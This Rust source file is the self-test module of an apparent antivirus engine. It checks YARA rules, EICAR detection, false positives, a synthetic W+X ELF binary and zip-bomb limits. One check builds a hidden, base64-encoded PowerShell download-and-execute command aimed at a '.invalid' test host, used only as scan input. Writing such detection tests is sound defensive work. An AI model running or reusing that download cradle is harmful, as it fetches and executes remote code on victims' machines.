//! Live zero-side-effect self-diagnostic checks for the 4-layer `av-core` engine.
//!
//! Used by `av-cli diagnose --self-test` and `av-ui` (`POST /api/diagnostics/selftest`)
//! to verify in milliseconds that YARA-X rules, false-positive guards, binary structural
//! inspection, script de-obfuscation, and anti-zip-bomb defenses are operating properly.

use std::io::Write;
use std::time::Instant;

use base64::Engine as _;
use serde::{Deserialize, Serialize};

use crate::archive::{ArchiveLimits, extract_recursive};
use crate::binary::BinaryAnomalyKind;
use crate::pipeline::{ScanEngine, Verdict};

/// Outcome of a single self-diagnostic health check.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DiagnosticCheck {
    /// Stable machine-readable identifier (e.g., `eicar_signature_detection`).
    pub id: String,
    /// Clear user-facing check title.
    pub title: String,
    /// `true` if the check verified healthy behavior.
    pub passed: bool,
    /// Concise diagnostic result detail.
    pub detail: String,
}

/// Aggregated report returned by an Aegis self-diagnostic run.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SelfTestReport {
    /// `true` only when every check in `checks` passed.
    pub passed: bool,
    /// Number of checks that passed.
    pub checks_passed: usize,
    /// Total checks executed.
    pub checks_total: usize,
    /// Total wall-clock duration in milliseconds.
    pub duration_ms: u64,
    /// Individual diagnostic check results.
    pub checks: Vec<DiagnosticCheck>,
}

impl SelfTestReport {
    /// Aggregates a list of [`DiagnosticCheck`] items into a [`SelfTestReport`].
    ///
    /// Complexity: $O(|checks|)$ time and space.
    pub fn from_checks(checks: Vec<DiagnosticCheck>, duration_ms: u64) -> Self {
        let checks_total = checks.len();
        let checks_passed = checks.iter().filter(|c| c.passed).count();
        Self {
            passed: checks_total > 0 && checks_passed == checks_total,
            checks_passed,
            checks_total,
            duration_ms,
            checks,
        }
    }
}

/// Executes 6 pure in-memory diagnostic checks against `engine` without touching disk:
/// 1. YARA-X rules loaded count (`> 0`).
/// 2. Live EICAR signature detection (`Verdict::Malicious`).
/// 3. Clean benign payload false-positive guard (`Verdict::Clean`, `score == 0`).
/// 4. Layer 3 ELF64 `W+X` binary structural anomaly detection.
/// 5. Layer 3 UTF-16LE PowerShell `-EncodedCommand` script de-obfuscation.
/// 6. Layer 3 bounded ZIP extractor anti-zip-bomb ceiling enforcement.
///
/// Complexity: $O(1)$ fixed tiny synthetic inputs (typically `< 5 ms`).
pub fn run_core_self_checks(engine: &ScanEngine) -> Vec<DiagnosticCheck> {
    let mut checks = Vec::with_capacity(6);

    // 1. Rules loaded
    let rule_count = engine.yara_rule_count();
    checks.push(DiagnosticCheck {
        id: "yara_rules_loaded".to_string(),
        title: "Reglas de detección YARA-X cargadas".to_string(),
        passed: rule_count > 0,
        detail: format!("{rule_count} regla(s) compiladas en memoria"),
    });

    // 2. EICAR live detection
    let eicar = assemble_eicar_bytes();
    let eicar_check = match engine.scan_bytes("selftest://eicar.com", &eicar) {
        Ok(rep) => DiagnosticCheck {
            id: "eicar_signature_detection".to_string(),
            title: "Detección de prueba estándar EICAR".to_string(),
            passed: rep.verdict == Verdict::Malicious && !rep.yara_matches.is_empty(),
            detail: format!("veredicto={}, score={}", rep.verdict, rep.score),
        },
        Err(err) => DiagnosticCheck {
            id: "eicar_signature_detection".to_string(),
            title: "Detección de prueba estándar EICAR".to_string(),
            passed: false,
            detail: format!("error de escaneo: {err}"),
        },
    };
    checks.push(eicar_check);

    // 3. Clean payload false-positive guard
    let benign = b"Aegis Antivirus self-test clean document: hello world 12345.\n";
    let clean_check = match engine.scan_bytes("selftest://clean.txt", benign) {
        Ok(rep) => DiagnosticCheck {
            id: "clean_false_positive_guard".to_string(),
            title: "Control de cero falsos positivos".to_string(),
            passed: rep.verdict == Verdict::Clean && rep.score == 0,
            detail: format!("veredicto={}, score={}", rep.verdict, rep.score),
        },
        Err(err) => DiagnosticCheck {
            id: "clean_false_positive_guard".to_string(),
            title: "Control de cero falsos positivos".to_string(),
            passed: false,
            detail: format!("error de escaneo: {err}"),
        },
    };
    checks.push(clean_check);

    // 4. Synthetic ELF64 W+X binary inspection
    let wx_elf = build_wx_elf64_sample();
    let elf_check = match engine.scan_bytes("selftest://wx_sample.elf", &wx_elf) {
        Ok(rep) => {
            let detected_wx = rep.binary_report.as_ref().is_some_and(|b| {
                b.anomalies
                    .iter()
                    .any(|a| a.kind == BinaryAnomalyKind::WritableExecutableSection)
            });
            DiagnosticCheck {
                id: "elf_wx_binary_parser".to_string(),
                title: "Inspección estructural de binarios (W+X)".to_string(),
                passed: detected_wx && rep.verdict != Verdict::Clean,
                detail: format!("anomalía W+X={detected_wx}, score={}", rep.score),
            }
        }
        Err(err) => DiagnosticCheck {
            id: "elf_wx_binary_parser".to_string(),
            title: "Inspección estructural de binarios (W+X)".to_string(),
            passed: false,
            detail: format!("error de análisis binario: {err}"),
        },
    };
    checks.push(elf_check);

    // 5. UTF-16LE PowerShell script de-obfuscation
    let ps_cmd = "IEX (New-Object Net.WebClient).DownloadString('http://selftest.invalid/p.ps1')";
    let utf16: Vec<u8> = ps_cmd.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let b64 = base64::engine::general_purpose::STANDARD.encode(utf16);
    let ps_payload = format!("powershell.exe -NoP -W Hidden -EncodedCommand {b64}");
    let script_check = match engine.scan_bytes("selftest://obfuscated.ps1", ps_payload.as_bytes()) {
        Ok(rep) => DiagnosticCheck {
            id: "script_utf16le_deobfuscation".to_string(),
            title: "Análisis de scripts ofuscados (UTF-16LE)".to_string(),
            passed: rep.verdict != Verdict::Clean && !rep.indicators.is_empty(),
            detail: format!(
                "veredicto={}, indicadores={}",
                rep.verdict,
                rep.indicators.len()
            ),
        },
        Err(err) => DiagnosticCheck {
            id: "script_utf16le_deobfuscation".to_string(),
            title: "Análisis de scripts ofuscados (UTF-16LE)".to_string(),
            passed: false,
            detail: format!("error de análisis de scripts: {err}"),
        },
    };
    checks.push(script_check);

    // 6. Anti-zip-bomb bounded archive extractor check
    let zip_check = match build_oversized_zip_sample() {
        Ok(zip_bytes) => {
            let tight = ArchiveLimits {
                max_depth: 3,
                max_entry_bytes: 64,
                max_total_bytes: 128,
                max_entries: 8,
            };
            match extract_recursive("selftest_bomb.zip", &zip_bytes, &tight) {
                Ok(res) => DiagnosticCheck {
                    id: "archive_anti_zip_bomb".to_string(),
                    title: "Protección anti-zip-bomb en archivos comprimidos".to_string(),
                    passed: res.limit_triggered && res.entries.is_empty(),
                    detail: if res.limit_triggered {
                        "límite de extracción activado correctamente".to_string()
                    } else {
                        "el límite anti-zip-bomb no se activó".to_string()
                    },
                },
                Err(err) => DiagnosticCheck {
                    id: "archive_anti_zip_bomb".to_string(),
                    title: "Protección anti-zip-bomb en archivos comprimidos".to_string(),
                    passed: false,
                    detail: format!("error inesperado: {err}"),
                },
            }
        }
        Err(err) => DiagnosticCheck {
            id: "archive_anti_zip_bomb".to_string(),
            title: "Protección anti-zip-bomb en archivos comprimidos".to_string(),
            passed: false,
            detail: format!("error generando ZIP de prueba: {err}"),
        },
    };
    checks.push(zip_check);

    checks
}

/// Convenience helper executing [`run_core_self_checks`] and returning a timed [`SelfTestReport`].
///
/// Complexity: $O(1)$ fixed tiny synthetic inputs.
pub fn run_core_self_test(engine: &ScanEngine) -> SelfTestReport {
    let started = Instant::now();
    let checks = run_core_self_checks(engine);
    let duration_ms = u64::try_from(started.elapsed().as_millis()).unwrap_or(u64::MAX);
    SelfTestReport::from_checks(checks, duration_ms)
}

fn assemble_eicar_bytes() -> Vec<u8> {
    let part_a = "X5O!P%@AP[4\\PZX54(P^)7CC)7}";
    let part_b = "$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
    format!("{part_a}{part_b}").into_bytes()
}

fn build_wx_elf64_sample() -> Vec<u8> {
    let code = [0x90u8; 64];
    let shstrtab = b"\0.text\0.shstrtab\0";
    let text_off = 64usize;
    let str_off = text_off + code.len();
    let shoff = (str_off + shstrtab.len() + 7) & !7;
    let mut buf = vec![0u8; shoff + 3 * 64];

    buf[0..4].copy_from_slice(b"\x7fELF");
    buf[4] = 2;
    buf[5] = 1;
    buf[6] = 1;
    buf[16..18].copy_from_slice(&2u16.to_le_bytes());
    buf[18..20].copy_from_slice(&62u16.to_le_bytes());
    buf[20..24].copy_from_slice(&1u32.to_le_bytes());
    buf[40..48].copy_from_slice(&(shoff as u64).to_le_bytes());
    buf[52..54].copy_from_slice(&64u16.to_le_bytes());
    buf[58..60].copy_from_slice(&64u16.to_le_bytes());
    buf[60..62].copy_from_slice(&3u16.to_le_bytes());
    buf[62..64].copy_from_slice(&2u16.to_le_bytes());

    buf[text_off..text_off + code.len()].copy_from_slice(&code);
    buf[str_off..str_off + shstrtab.len()].copy_from_slice(shstrtab);

    // Section 1: .text with SHF_WRITE | SHF_ALLOC | SHF_EXECINSTR (W+X)
    let s1 = shoff + 64;
    buf[s1..s1 + 4].copy_from_slice(&1u32.to_le_bytes());
    buf[s1 + 4..s1 + 8].copy_from_slice(&1u32.to_le_bytes());
    buf[s1 + 8..s1 + 16].copy_from_slice(&(0x1u64 | 0x2 | 0x4).to_le_bytes());
    buf[s1 + 24..s1 + 32].copy_from_slice(&(text_off as u64).to_le_bytes());
    buf[s1 + 32..s1 + 40].copy_from_slice(&(code.len() as u64).to_le_bytes());

    // Section 2: .shstrtab
    let s2 = shoff + 128;
    buf[s2..s2 + 4].copy_from_slice(&7u32.to_le_bytes());
    buf[s2 + 4..s2 + 8].copy_from_slice(&3u32.to_le_bytes());
    buf[s2 + 24..s2 + 32].copy_from_slice(&(str_off as u64).to_le_bytes());
    buf[s2 + 32..s2 + 40].copy_from_slice(&(shstrtab.len() as u64).to_le_bytes());

    buf
}

fn build_oversized_zip_sample() -> Result<Vec<u8>, std::io::Error> {
    let mut cursor = std::io::Cursor::new(Vec::new());
    {
        let mut writer = zip::ZipWriter::new(&mut cursor);
        let opts = zip::write::SimpleFileOptions::default()
            .compression_method(zip::CompressionMethod::Deflated);
        writer
            .start_file("bomb.bin", opts)
            .map_err(std::io::Error::other)?;
        writer.write_all(&[0x41u8; 4096])?;
        writer.finish().map_err(std::io::Error::other)?;
    }
    Ok(cursor.into_inner())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::pipeline::ScanConfig;
    use crate::yara::YaraEngine;

    #[test]
    fn core_self_test_passes_with_rules_and_flags_missing_rules()
    -> Result<(), Box<dyn std::error::Error>> {
        let rules_dir = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../..")
            .join("rules");
        let yara = YaraEngine::from_directory(&rules_dir)?;
        let engine = ScanEngine::new(yara, ScanConfig::default())?;

        let report = run_core_self_test(&engine);
        assert!(
            report.passed,
            "expected all core self-tests to pass: {report:?}"
        );
        assert_eq!(report.checks_passed, 6);
        assert_eq!(report.checks_total, 6);

        // With empty YARA engine, rule and EICAR checks must fail cleanly without panicking.
        let empty_engine = ScanEngine::new(YaraEngine::empty(), ScanConfig::default())?;
        let degraded = run_core_self_test(&empty_engine);
        assert!(!degraded.passed);
        assert!(
            degraded
                .checks
                .iter()
                .any(|c| c.id == "eicar_signature_detection" && !c.passed)
        );
        Ok(())
    }
}
